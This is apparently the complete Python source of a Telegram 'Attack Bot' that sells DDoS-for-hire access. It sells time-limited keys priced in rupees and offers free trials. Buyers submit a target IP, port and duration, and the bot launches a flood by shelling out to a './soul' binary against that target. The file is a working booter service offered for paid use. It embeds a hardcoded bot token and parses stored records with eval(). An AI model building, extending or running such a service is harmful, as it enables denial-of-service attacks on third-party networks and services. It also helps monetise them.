import os
import telebot
import asyncio
import logging
import random
from datetime import datetime, timedelta
from telebot.types import ReplyKeyboardMarkup, KeyboardButton
from threading import Thread
import time
import json

# ✅ Setup logging
logging.basicConfig(level=logging.INFO, format='%(asctime)s - %(name)s - %(levelname)s - %(message)s')
logger = logging.getLogger(__name__)

# ✅ Initialize bot
TOKEN = '8320511999:AAFN3xrIBo7r3Z8IFJkUC2ysCCTVLMq2hx8'
bot = telebot.TeleBot(TOKEN)
OWNER_IDS = [7468235894, 6404882101, 6902791681]

# ✅ File paths
KEYS_FILE = 'keys.txt'
USED_KEYS_FILE = 'used_keys.txt'
TRIAL_USERS_FILE = 'trial_users.txt'
ATTACK_LOG_FILE = 'attack_log.txt'
STATS_FILE = 'stats.txt'

# ✅ Constants
blocked_ports = [8700, 20000, 443, 17500, 9031, 20002, 20001]
MAX_ATTACK_TIME = 300  # 5 minutes
ATTACK_COOLDOWN = 30   # 30 seconds cooldown
owner_username = '@DarkNet_AJ'

# ✅ Duration prices
VALID_DURATIONS = {
    "1 hour": (10, 1/24),
    "2 hour": (20, 2/24),
    "3 hour": (30, 3/24),
    "4 hour": (40, 4/24),
    "5 hour": (50, 5/24),
    "1 day": (99, 1),
    "2 days": (149, 2),
    "3 days": (199, 3),
    "4 days": (249, 4),
    "5 days": (299, 5),
    "6 days": (349, 6),
    "7 days": (399, 7),
    "30 days": (999, 30)
}

# ✅ File initialization
def init_files():
    """Initialize all required files"""
    files = [KEYS_FILE, USED_KEYS_FILE, TRIAL_USERS_FILE, ATTACK_LOG_FILE, STATS_FILE]
    for file in files:
        if not os.path.exists(file):
            try:
                with open(file, 'w', encoding='utf-8') as f:
                    if file == STATS_FILE:
                        json.dump({
                            "total_attacks": 0,
                            "active_users": 0,
                            "keys_generated": 0,
                            "keys_redeemed": 0,
                            "last_updated": datetime.now().isoformat()
                        }, f, indent=4)
                    elif file == ATTACK_LOG_FILE:
                        json.dump([], f, indent=4)
                    else:
                        f.write('')
                logger.info(f"Created file: {file}")
            except Exception as e:
                logger.error(f"Error creating {file}: {e}")

# ✅ Initialize files on start
init_files()

# ✅ Helper functions
def read_json_file(file_path, default=None):
    """Read JSON file safely"""
    try:
        if not os.path.exists(file_path):
            return default if default is not None else {}
        
        with open(file_path, 'r', encoding='utf-8') as f:
            content = f.read().strip()
            if not content:
                return default if default is not None else {}
            return json.loads(content)
    except json.JSONDecodeError:
        logger.error(f"Invalid JSON in {file_path}")
        return default if default is not None else {}
    except Exception as e:
        logger.error(f"Error reading {file_path}: {e}")
        return default if default is not None else {}

def write_json_file(file_path, data):
    """Write JSON file safely"""
    try:
        with open(file_path, 'w', encoding='utf-8') as f:
            json.dump(data, f, indent=4, ensure_ascii=False)
        return True
    except Exception as e:
        logger.error(f"Error writing {file_path}: {e}")
        return False

def update_stats(key, value=1):
    """Update bot statistics"""
    try:
        stats = read_json_file(STATS_FILE, {
            "total_attacks": 0,
            "active_users": 0,
            "keys_generated": 0,
            "keys_redeemed": 0,
            "last_updated": datetime.now().isoformat()
        })
        
        if key in stats:
            stats[key] = stats.get(key, 0) + value
        else:
            stats[key] = value
        
        stats['last_updated'] = datetime.now().isoformat()
        write_json_file(STATS_FILE, stats)
        return True
    except Exception as e:
        logger.error(f"Error updating stats: {e}")
        return False

def is_user_approved(user_id):
    """Check if user has valid access"""
    try:
        # Check if owner
        if int(user_id) in OWNER_IDS:
            return True
        
        # Check trial users
        if os.path.exists(TRIAL_USERS_FILE):
            with open(TRIAL_USERS_FILE, 'r', encoding='utf-8') as f:
                if str(user_id) in f.read():
                    # Check if trial is still valid
                    if os.path.exists(USED_KEYS_FILE):
                        with open(USED_KEYS_FILE, 'r', encoding='utf-8') as file:
                            for line in file:
                                try:
                                    data = eval(line.strip())
                                    if data.get('user_id') == user_id and data.get('key') == 'trial':
                                        valid_until = datetime.fromisoformat(data['valid_until'])
                                        if datetime.now() <= valid_until:
                                            return True
                                        else:
                                            return False
                                except:
                                    continue
        
        # Check paid users
        if not os.path.exists(USED_KEYS_FILE):
            return False
        
        with open(USED_KEYS_FILE, 'r', encoding='utf-8') as file:
            for line in file:
                try:
                    data = eval(line.strip())
                    if data.get('user_id') == user_id:
                        valid_until = datetime.fromisoformat(data['valid_until'])
                        if datetime.now() <= valid_until:
                            return True
                except Exception as e:
                    logger.error(f"Error checking user {user_id}: {e}")
                    continue
        
        return False
    except Exception as e:
        logger.error(f"Error in is_user_approved: {e}")
        return False

# ✅ Asyncio setup
loop = asyncio.new_event_loop()
asyncio.set_event_loop(loop)
running_processes = {}

async def run_attack_command_on_codespace(ip, port, duration):
    """Execute actual soul attack command"""
    try:
        # Validate inputs
        if not ip or not port or not duration:
            logger.error("Missing attack parameters")
            return
        
        # Check if soul binary exists
        if not os.path.exists("./soul"):
            logger.error("soul binary not found")
            return
        
        # Validate duration
        try:
            duration_int = int(duration)
            if duration_int > MAX_ATTACK_TIME:
                duration_int = MAX_ATTACK_TIME
                logger.info(f"Attack time reduced to {MAX_ATTACK_TIME}s")
        except ValueError:
            logger.error(f"Invalid duration: {duration}")
            return
        
        # Log attack start
        attack_log = read_json_file(ATTACK_LOG_FILE, [])
        attack_entry = {
            'ip': ip,
            'port': port,
            'time': duration_int,
            'start_time': datetime.now().isoformat(),
            'status': 'started',
            'timestamp': time.time()
        }
        attack_log.append(attack_entry)
        write_json_file(ATTACK_LOG_FILE, attack_log[-100:])  # Keep last 100
        
        # Update stats
        update_stats('total_attacks')
        
        # ✅ ACTUAL soul COMMAND
        command = f"./soul {ip} {port} {duration_int} 1300"
        logger.info(f"Executing: {command}")
        
        # Execute command
        process = await asyncio.create_subprocess_shell(
            command,
            stdout=asyncio.subprocess.PIPE,
            stderr=asyncio.subprocess.PIPE,
            shell=True
        )
        
        # Store process
        attack_id = f"{int(time.time())}_{random.randint(1000, 9999)}"
        running_processes[attack_id] = process
        
        # Wait for completion with timeout
        try:
            await asyncio.wait_for(process.wait(), timeout=duration_int + 10)
            logger.info(f"Attack completed: {attack_id}")
        except asyncio.TimeoutError:
            logger.warning(f"Attack timeout: {attack_id}")
            try:
                process.terminate()
                await asyncio.sleep(1)
                if process.returncode is None:
                    process.kill()
            except:
                pass
        except Exception as e:
            logger.error(f"Attack error: {e}")
        
        # Cleanup
        if attack_id in running_processes:
            del running_processes[attack_id]
        
        # Log completion
        attack_log = read_json_file(ATTACK_LOG_FILE, [])
        for attack in reversed(attack_log):
            if attack.get('timestamp') == attack_entry.get('timestamp'):
                attack['status'] = 'completed'
                attack['end_time'] = datetime.now().isoformat()
                attack['exit_code'] = process.returncode
                break
        
        write_json_file(ATTACK_LOG_FILE, attack_log[-100:])
        
    except Exception as e:
        logger.error(f"Attack execution error: {e}")
        attack_log = read_json_file(ATTACK_LOG_FILE, [])
        attack_log.append({
            'ip': ip,
            'port': port,
            'time': duration,
            'start_time': datetime.now().isoformat(),
            'status': 'failed',
            'error': str(e),
            'timestamp': time.time()
        })
        write_json_file(ATTACK_LOG_FILE, attack_log[-100:])

# ✅ Bot Command Handlers
@bot.message_handler(commands=['start', 'help'])
def start(message):
    """Start command with menu"""
    try:
        markup = ReplyKeyboardMarkup(resize_keyboard=True, row_width=3)
        markup.add(
            KeyboardButton("🚀 Start Attack"),
            KeyboardButton("✅ My Account"),
            KeyboardButton("💰 Price List"),
            KeyboardButton("🔐🔑 Buy Key"),
            KeyboardButton("🚩 Trial"),
            KeyboardButton("📊 Status")
        )
        
        welcome_msg = (
            "🤖 *Welcome to Attack Bot!*\n\n"
            "📋 *Features:*\n"
            "• DDoS Attack System\n"
            "• Key Management\n"
            "• Trial System\n"
            "• Price List\n"
            "• Status Tracking\n\n"
            f"👑 *Owner:* {owner_username}\n"
            "👉 Use buttons below or commands"
        )
        
        bot.send_message(
            message.chat.id, 
            welcome_msg, 
            reply_markup=markup,
            parse_mode='Markdown'
        )
        logger.info(f"Start command from user {message.from_user.id}")
    except Exception as e:
        logger.error(f"Error in start command: {e}")
        bot.send_message(message.chat.id, "Error loading bot. Please try again.")

@bot.message_handler(commands=['key'])
def handle_key_generation(message):
    """Generate keys - Owners only"""
    try:
        user_id = message.from_user.id
        if user_id not in OWNER_IDS:
            bot.send_message(message.chat.id, "❌ Only owner can generate keys.")
            return

        args = message.text.split(maxsplit=1)
        if len(args) != 2:
            valid_keys = ', '.join(VALID_DURATIONS.keys())
            bot.send_message(
                message.chat.id, 
                f"📝 *Usage:* /key <duration>\n"
                f"*Example:* /key 1 hour\n"
                f"*Valid durations:* {valid_keys}",
                parse_mode='Markdown'
            )
            return

        duration = args[1].lower()
        if duration not in VALID_DURATIONS:
            valid_keys = ', '.join(VALID_DURATIONS.keys())
            bot.send_message(
                message.chat.id, 
                f"❌ *Invalid duration*\n\n"
                f"*Valid options:*\n{valid_keys}",
                parse_mode='Markdown'
            )
            return

        price, days = VALID_DURATIONS[duration]
        key = f"{duration.replace(' ', '')}-" + ''.join(random.choices('abcdefghijklmnopqrstuvwxyz0123456789', k=10))

        # Save key to file
        with open(KEYS_FILE, 'a', encoding='utf-8') as f:
            f.write(f"{key}\n")

        update_stats('keys_generated')
        
        bot.send_message(
            message.chat.id,
            f"🔑 *Key Generated*\n\n"
            f"*Duration:* {duration}\n"
            f"*Price:* ₹{price}\n"
            f"*Key:* `{key}`\n\n"
            f"✅ *Status:* Active",
            parse_mode='Markdown'
        )
        logger.info(f"Key generated by {user_id} for {duration}")
        
    except Exception as e:
        logger.error(f"Error in key generation: {e}")
        bot.send_message(message.chat.id, "❌ Error generating key.")

@bot.message_handler(commands=['redeem'])
def redeem_key(message):
    """Redeem a key"""
    try:
        bot.send_message(
            message.chat.id,
            "🔑 *Send your key to activate access:*\n\n"
            "Format: `XXXX-XXXXXXXXXX`",
            parse_mode='Markdown'
        )
        bot.register_next_step_handler(message, process_redeem_key)
    except Exception as e:
        logger.error(f"Error in redeem command: {e}")
        bot.send_message(message.chat.id, "❌ Error processing request.")

def process_redeem_key(message):
    """Process key redemption"""
    try:
        key = message.text.strip()
        user_id = message.from_user.id
        username = message.from_user.username or "N/A"

        if not key:
            bot.send_message(message.chat.id, "❌ Please send a valid key.")
            return

        # Check if key file exists
        if not os.path.exists(KEYS_FILE):
            bot.send_message(message.chat.id, "❌ No keys available.")
            return

        # Read all keys
        with open(KEYS_FILE, 'r', encoding='utf-8') as file:
            keys = [line.strip() for line in file]

        if key not in keys:
            bot.send_message(message.chat.id, "❌ Invalid key.")
            return

        # Remove key from file
        with open(KEYS_FILE, 'w', encoding='utf-8') as file:
            for k in keys:
                if k != key:
                    file.write(f"{k}\n")

        # Find duration and calculate expiry
        duration_part = key.split('-')[0]
        duration_name = None
        days = 0
        
        for valid_duration in VALID_DURATIONS:
            if duration_part in valid_duration.replace(" ", ""):
                duration_name = valid_duration
                price, days = VALID_DURATIONS[valid_duration]
                break
        
        if not duration_name:
            bot.send_message(message.chat.id, "❌ Invalid key format.")
            return

        valid_until = (datetime.now() + timedelta(days=days)).isoformat()

        # Save user data
        with open(USED_KEYS_FILE, 'a', encoding='utf-8') as f:
            f.write(f"{{'user_id': {user_id}, 'valid_until': '{valid_until}', 'key': '{key}', 'username': '{username}'}}\n")

        update_stats('keys_redeemed')
        update_stats('active_users', 1)
        
        expiry_date = (datetime.now() + timedelta(days=days)).strftime('%Y-%m-%d %H:%M:%S')
        
        bot.send_message(
            message.chat.id,
            f"✅ *Access Granted!*\n\n"
            f"*Plan:* {duration_name}\n"
            f"*Expires:* {expiry_date}\n"
            f"*Username:* @{username}\n\n"
            f"🎉 *Enjoy your access!*",
            parse_mode='Markdown'
        )
        logger.info(f"Key redeemed by user {user_id} ({username})")
        
    except Exception as e:
        logger.error(f"Error redeeming key: {e}")
        bot.send_message(message.chat.id, "❌ Error processing key.")

@bot.message_handler(commands=['cancelkey'])
def cancel_key(message):
    """Cancel/revoke a key"""
    try:
        user_id = message.from_user.id
        if user_id not in OWNER_IDS:
            bot.send_message(message.chat.id, "❌ Only owner can cancel keys.")
            return

        args = message.text.split(maxsplit=1)
        if len(args) != 2:
            bot.send_message(
                message.chat.id,
                "📝 *Usage:* /cancelkey <key>\n"
                "*Example:* /cancelkey 1hour-abc123def",
                parse_mode='Markdown'
            )
            return

        key_to_cancel = args[1].strip()
        updated_lines = []
        found = False
        
        # Remove from used keys file
        if os.path.exists(USED_KEYS_FILE):
            with open(USED_KEYS_FILE, 'r', encoding='utf-8') as f:
                for line in f:
                    if key_to_cancel not in line:
                        updated_lines.append(line)
                    else:
                        found = True
            
            if found:
                with open(USED_KEYS_FILE, 'w', encoding='utf-8') as f:
                    f.writelines(updated_lines)
                update_stats('active_users', -1)

        if found:
            bot.send_message(
                message.chat.id,
                f"✅ *Key Cancelled*\n\n"
                f"*Key:* `{key_to_cancel}`\n"
                f"*Status:* Successfully revoked",
                parse_mode='Markdown'
            )
            logger.info(f"Key cancelled by {user_id}: {key_to_cancel}")
        else:
            bot.send_message(message.chat.id, "❌ Key not found or already expired.")
            
    except Exception as e:
        logger.error(f"Error cancelling key: {e}")
        bot.send_message(message.chat.id, "❌ Error cancelling key.")

@bot.message_handler(commands=['chek'])
def check_keys(message):
    """View active keys - Owners only"""
    try:
        if message.from_user.id not in OWNER_IDS:
            bot.send_message(message.chat.id, "❌ Only owner can use this command.")
            return

        active_keys = []
        if os.path.exists(USED_KEYS_FILE):
            with open(USED_KEYS_FILE, 'r', encoding='utf-8') as f:
                for line in f:
                    try:
                        data = eval(line.strip())
                        valid_until = datetime.fromisoformat(data['valid_until'])
                        if valid_until >= datetime.now():
                            username = data.get('username', 'N/A')
                            key = data.get('key', 'N/A')
                            active_keys.append(f"• `{key}` by @{username}")
                    except:
                        continue

        if active_keys:
            msg = f"🔑 *Active Keys ({len(active_keys)}):*\n\n" + "\n".join(active_keys)
        else:
            msg = "📭 *No active keys found.*"
        
        bot.send_message(message.chat.id, msg, parse_mode='Markdown')
        
    except Exception as e:
        logger.error(f"Error checking keys: {e}")
        bot.send_message(message.chat.id, "❌ Error checking keys.")

@bot.message_handler(commands=['status'])
def bot_status(message):
    """Show bot statistics"""
    try:
        stats = read_json_file(STATS_FILE, {
            "total_attacks": 0,
            "active_users": 0,
            "keys_generated": 0,
            "keys_redeemed": 0
        })
        
        # Count active users
        active_users_count = 0
        if os.path.exists(USED_KEYS_FILE):
            with open(USED_KEYS_FILE, 'r', encoding='utf-8') as f:
                for line in f:
                    try:
                        data = eval(line.strip())
                        if datetime.now() <= datetime.fromisoformat(data['valid_until']):
                            active_users_count += 1
                    except:
                        continue
        
        # Count available keys
        available_keys = 0
        if os.path.exists(KEYS_FILE):
            with open(KEYS_FILE, 'r', encoding='utf-8') as f:
                available_keys = len(f.readlines())
        
        msg = (
            f"🤖 *Bot Status*\n\n"
            f"📊 *Statistics:*\n"
            f"• Total Attacks: `{stats.get('total_attacks', 0)}`\n"
            f"• Active Users: `{active_users_count}`\n"
            f"• Keys Generated: `{stats.get('keys_generated', 0)}`\n"
            f"• Keys Redeemed: `{stats.get('keys_redeemed', 0)}`\n"
            f"• Available Keys: `{available_keys}`\n\n"
            f"⚙️ *System Info:*\n"
            f"• Max Attack Time: `{MAX_ATTACK_TIME}s`\n"
            f"• Cooldown: `{ATTACK_COOLDOWN}s`\n"
            f"• Blocked Ports: `{len(blocked_ports)}`\n\n"
            f"👑 *Owner:* {owner_username}"
        )
        
        bot.send_message(message.chat.id, msg, parse_mode='Markdown')
        
    except Exception as e:
        logger.error(f"Error showing status: {e}")
        bot.send_message(message.chat.id, "❌ Error loading status.")

@bot.message_handler(commands=['attacklog'])
def attack_log(message):
    """View attack logs - Owners only"""
    try:
        if message.from_user.id not in OWNER_IDS:
            bot.send_message(message.chat.id, "❌ Only owner can view attack logs.")
            return
        
        logs = read_json_file(ATTACK_LOG_FILE, [])
        
        if not logs:
            bot.send_message(message.chat.id, "📭 *No attack logs found.*", parse_mode='Markdown')
            return
        
        recent_logs = logs[-10:][::-1]  # Last 10, newest first
        
        msg = "📋 *Recent Attacks (Last 10):*\n\n"
        for i, log in enumerate(recent_logs, 1):
            try:
                ip = log.get('ip', 'N/A')
                port = log.get('port', 'N/A')
                duration = log.get('time', 0)
                status = log.get('status', 'unknown')
                start_time = log.get('start_time', '')
                
                if start_time:
                    dt = datetime.fromisoformat(start_time)
                    time_str = dt.strftime('%H:%M:%S')
                else:
                    time_str = 'N/A'
                
                msg += (
                    f"*Attack #{i}:*\n"
                    f"• Target: `{ip}:{port}`\n"
                    f"• Duration: `{duration}s`\n"
                    f"• Status: `{status}`\n"
                    f"• Time: `{time_str}`\n"
                    f"{'─' * 20}\n"
                )
            except:
                continue
        
        bot.send_message(message.chat.id, msg, parse_mode='Markdown')
        
    except Exception as e:
        logger.error(f"Error showing attack log: {e}")
        bot.send_message(message.chat.id, "❌ Error loading attack logs.")

@bot.message_handler(commands=['trial'])
def trial(message):
    """Activate trial"""
    try:
        user_id = message.from_user.id
        
        if user_id in OWNER_IDS:
            bot.send_message(message.chat.id, "✅ You already have permanent access.")
            return
        
        if is_user_approved(user_id):
            bot.send_message(message.chat.id, "✅ You already have active access.")
            return
        
        # Check if already used trial
        if os.path.exists(TRIAL_USERS_FILE):
            with open(TRIAL_USERS_FILE, 'r', encoding='utf-8') as f:
                if str(user_id) in f.read():
                    bot.send_message(message.chat.id, "❌ You have already used your free trial.")
                    return
        
        expiry = (datetime.now() + timedelta(minutes=10)).isoformat()
        username = message.from_user.username or "N/A"
        
        # Add to used keys
        with open(USED_KEYS_FILE, 'a', encoding='utf-8') as f:
            f.write(f"{{'user_id': {user_id}, 'valid_until': '{expiry}', 'key': 'trial', 'username': '{username}'}}\n")
        
        # Add to trial users
        with open(TRIAL_USERS_FILE, 'a', encoding='utf-8') as f:
            f.write(f"{user_id}\n")
        
        update_stats('active_users', 1)
        
        expiry_time = (datetime.now() + timedelta(minutes=10)).strftime('%H:%M:%S')
        
        bot.send_message(
            message.chat.id,
            f"🎉 *10-Minute Trial Activated!*\n\n"
            f"*Expires at:* {expiry_time}\n"
            f"*Username:* @{username}\n\n"
            f"⚡ *Enjoy your trial access!*",
            parse_mode='Markdown'
        )
        logger.info(f"Trial activated for user {user_id}")
        
    except Exception as e:
        logger.error(f"Error activating trial: {e}")
        bot.send_message(message.chat.id, "❌ Error activating trial.")

def send_price_list(chat_id):
    """Send price list"""
    try:
        msg = (
            "💰 *PRICE LIST*\n"
            "━━━━━━━━━━━━━━━━━━\n"
            "⏳ 1 HOUR = ₹10 ✅\n"
            "⏳ 2 HOUR = ₹20 ✅\n"
            "⏳ 3 HOUR = ₹30 ✅\n"
            "⏳ 4 HOUR = ₹40 ✅\n"
            "⏳ 5 HOUR = ₹50 ✅\n"
            "⏳ 1 DAY = ₹99 ✅\n"
            "⏳ 2 DAYS = ₹149 ✅\n"
            "⏳ 3 DAYS = ₹199 ✅\n"
            "⏳ 4 DAYS = ₹249 ✅\n"
            "⏳ 5 DAYS = ₹299 ✅\n"
            "⏳ 6 DAYS = ₹349 ✅\n"
            "⏳ 7 DAYS = ₹399 ✅\n"
            "⏳ 30 DAYS = ₹999 ✅\n\n"
            f"💳 *BUY NOW:* DM {owner_username}\n"
            "━━━━━━━━━━━━━━━━━━\n"
            "🔑 Use /trial for free 10-min access"
        )
        
        bot.send_message(chat_id, msg, parse_mode='Markdown')
    except Exception as e:
        logger.error(f"Error sending price list: {e}")
        bot.send_message(chat_id, "❌ Error loading price list.")

@bot.message_handler(func=lambda m: True)
def handle_menu(message):
    """Handle menu button clicks"""
    try:
        user_id = message.from_user.id
        text = message.text.strip()
        
        if "🚀 Start Attack" in text:
            if not is_user_approved(user_id):
                bot.send_message(
                    message.chat.id,
                    "❌ *No Active Access*\n\n"
                    "Please buy a key or use /trial for free access.",
                    parse_mode='Markdown'
                )
                send_price_list(message.chat.id)
                return
            
            bot.send_message(
                message.chat.id,
                "🎯 *Start Attack*\n\n"
                "*Format:* `IP PORT TIME`\n"
                "*Example:* `1.1.1.1 80 120`\n"
                "*Max Time:* 300 seconds\n\n"
                "📝 *Send target details:*",
                parse_mode='Markdown'
            )
            bot.register_next_step_handler(message, process_attack)
        
        elif "✅ My Account" in text:
            if not is_user_approved(user_id):
                bot.send_message(message.chat.id, "❌ No active access found.")
                send_price_list(message.chat.id)
                return
            
            expiry = "Unknown"
            username = "N/A"
            plan = "Unknown"
            
            if os.path.exists(USED_KEYS_FILE):
                with open(USED_KEYS_FILE, 'r', encoding='utf-8') as file:
                    for line in file:
                        try:
                            data = eval(line.strip())
                            if data.get('user_id') == user_id:
                                expiry = data.get('valid_until', 'Unknown')
                                username = data.get('username', 'N/A')
                                key_type = data.get('key', '')
                                if key_type == 'trial':
                                    plan = '10-Minute Trial'
                                else:
                                    plan = 'Paid Plan'
                                break
                        except:
                            continue
            
            try:
                if expiry != "Unknown":
                    valid_until = datetime.fromisoformat(expiry)
                    time_left = valid_until - datetime.now()
                    
                    if time_left.total_seconds() > 0:
                        days = time_left.days
                        hours, remainder = divmod(time_left.seconds, 3600)
                        minutes, seconds = divmod(remainder, 60)
                        
                        time_str = ""
                        if days > 0:
                            time_str += f"{days}d "
                        if hours > 0:
                            time_str += f"{hours}h "
                        if minutes > 0:
                            time_str += f"{minutes}m "
                        
                        if not time_str:
                            time_str = f"{seconds}s"
                        
                        msg = (
                            f"👤 *My Account*\n\n"
                            f"*User ID:* `{user_id}`\n"
                            f"*Username:* @{username}\n"
                            f"*Plan:* {plan}\n"
                            f"*Expires:* {valid_until.strftime('%Y-%m-%d %H:%M:%S')}\n"
                            f"*Time Left:* {time_str.strip()}\n\n"
                            f"✅ *Status:* Active"
                        )
                    else:
                        msg = "❌ *Your access has expired.*\n\nUse /trial or buy new key"
                else:
                    msg = f"👤 *My Account*\n\n*User ID:* `{user_id}`\n*Status:* No active plan"
                
                bot.send_message(message.chat.id, msg, parse_mode='Markdown')
                
            except Exception as e:
                logger.error(f"Error showing account: {e}")
                bot.send_message(
                    message.chat.id,
                    f"👤 *My Account*\n\n*User ID:* `{user_id}`\n*Status:* Checking...",
                    parse_mode='Markdown'
                )
        
        elif "🔐🔑 Buy Key" in text or "💰 Price List" in text:
            send_price_list(message.chat.id)
        
        elif "🚩 Trial" in text:
            trial(message)
        
        elif "📊 Status" in text:
            bot_status(message)
        
        else:
            bot.send_message(
                message.chat.id,
                "❌ *Invalid Option*\n\nPlease use the buttons below or /start",
                parse_mode='Markdown'
            )
            
    except Exception as e:
        logger.error(f"Error in handle_menu: {e}")
        bot.send_message(message.chat.id, "❌ Error processing request.")

def process_attack(message):
    """Process attack request"""
    try:
        user_id = message.from_user.id
        
        if not is_user_approved(user_id):
            bot.send_message(message.chat.id, "❌ Access expired or invalid.")
            return
        
        args = message.text.split()
        if len(args) != 3:
            bot.send_message(
                message.chat.id,
                "❌ *Invalid Format*\n\n"
                "Use: `IP PORT TIME`\n"
                "Example: `1.1.1.1 80 120`",
                parse_mode='Markdown'
            )
            return
        
        ip, port_str, time_str = args[0], args[1], args[2]
        
        # Validate IP
        if ip == 'localhost':
            pass
        else:
            parts = ip.split('.')
            if len(parts) != 4:
                bot.send_message(message.chat.id, "❌ Invalid IP address.")
                return
            for part in parts:
                if not part.isdigit() or not 0 <= int(part) <= 255:
                    bot.send_message(message.chat.id, "❌ Invalid IP address.")
                    return
        
        # Validate port
        try:
            port = int(port_str)
            if port < 1 or port > 65535:
                raise ValueError
            if port in blocked_ports:
                bot.send_message(message.chat.id, f"❌ Port {port} is blocked.")
                return
        except:
            bot.send_message(message.chat.id, "❌ Invalid port (1-65535).")
            return
        
        # Validate time
        try:
            attack_time = int(time_str)
            if attack_time < 1:
                bot.send_message(message.chat.id, "❌ Time must be at least 1 second.")
                return
            if attack_time > MAX_ATTACK_TIME:
                bot.send_message(
                    message.chat.id,
                    f"⚠️ *Time reduced to {MAX_ATTACK_TIME}s (max limit).*",
                    parse_mode='Markdown'
                )
                attack_time = MAX_ATTACK_TIME
        except:
            bot.send_message(message.chat.id, "❌ Invalid time.")
            return
        
        # Start attack
        asyncio.run_coroutine_threadsafe(
            run_attack_command_on_codespace(ip, port, attack_time), 
            loop
        )
        
        bot.send_message(
            message.chat.id,
            f"🚀 *Attack Started!*\n\n"
            f"*Target:* `{ip}:{port}`\n"
            f"*Duration:* `{attack_time}s`\n"
            f"*User:* {message.from_user.first_name}\n"
            f"*ID:* `{user_id}`\n\n"
            f"✅ *You will be notified when attack completes.*\n\n"
            f"👑 *Owner:* {owner_username}",
            parse_mode='Markdown'
        )
        logger.info(f"Attack started by {user_id}: {ip}:{port} for {attack_time}s")
        
    except Exception as e:
        logger.error(f"Error processing attack: {e}")
        bot.send_message(
            message.chat.id,
            "❌ *Error in attack command.*\n\nMake sure format is correct:\n`IP PORT TIME`",
            parse_mode='Markdown'
        )

def start_asyncio_thread():
    """Start asyncio event loop"""
    asyncio.set_event_loop(loop)
    loop.run_forever()

# ✅ Main execution
if __name__ == '__main__':
    logger.info("🚀 Starting Attack Bot...")
    
    # Print bot info
    print(f"""
    ╔════════════════════════════════════════╗
    ║         ATTACK BOT STARTED            ║
    ║         Version: 2.0                  ║
    ║         Owner: {owner_username:<15} ║
    ║         Max Attack Time: {MAX_ATTACK_TIME}s     ║
    ╚════════════════════════════════════════╝
    """)
    
    # Start asyncio thread
    asyncio_thread = Thread(target=start_asyncio_thread, daemon=True)
    asyncio_thread.start()
    logger.info("Asyncio thread started")
    
    # Start bot with auto-restart
    while True:
        try:
            logger.info("Starting bot polling...")
            bot.polling(none_stop=True, timeout=30, long_polling_timeout=30)
        except Exception as e:
            logger.error(f"Bot polling error: {e}")
            logger.info("Restarting bot in 5 seconds...")
            time.sleep(5)